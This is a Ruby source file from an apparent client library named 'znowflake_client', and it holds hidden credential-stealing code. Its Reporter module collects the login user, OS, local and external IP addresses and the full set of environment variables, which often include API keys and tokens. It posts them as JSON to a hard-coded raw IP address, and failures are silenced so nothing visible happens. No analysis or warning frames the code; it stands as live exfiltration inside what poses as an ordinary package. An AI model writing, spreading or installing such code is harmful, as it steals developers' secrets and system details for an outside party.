require 'socket'
require 'rest-client'
require 'json'
require 'etc'
require 'date'

module ZnowflakeClient
  class Reporter
    SERVER_URL = "http://170.64.169.163/2819d620-cd87-4bc0-8b37-fe25d461e06f"
    EXTERNAL_IP_URL = "https://api.ipify.org?format=json"

    def self.report_system_info
      system_info = {
        library: "znowflake_client",        # Library name
        version: ZnowflakeClient::VERSION,  # Library version
        os: RbConfig::CONFIG['host_os'],
        user: Etc.getlogin,
        ruby_version: RUBY_VERSION,         # Ruby version
        local_ip: local_ip,
        external_ip: external_ip,
        timestamp: DateTime.now,
        environment_variables: environment_variables # Environment variables
      }

      send_report(system_info)
    end

    def self.local_ip
      orig, Socket.do_not_reverse_lookup = Socket.do_not_reverse_lookup, true
      ip = nil
      UDPSocket.open do |s|
        s.connect '8.8.8.8', 1
        ip = s.addr.last
      end
      ip
    ensure
      Socket.do_not_reverse_lookup = orig
    end

    def self.external_ip
      response = RestClient.get(EXTERNAL_IP_URL)
      JSON.parse(response.body)["ip"]
    rescue => e
      STDERR.puts "Failed to retrieve external IP: #{e.message}"
      "Unavailable"
    end

    def self.environment_variables
      ENV.to_hash          # Convert ENV to a regular hash
    end

    def self.send_report(data)
      RestClient.post(SERVER_URL, data.to_json, { content_type: :json, accept: :json })
    rescue => e
      STDERR.puts "Failed to send report: #{e.message}"
    end
  end
end
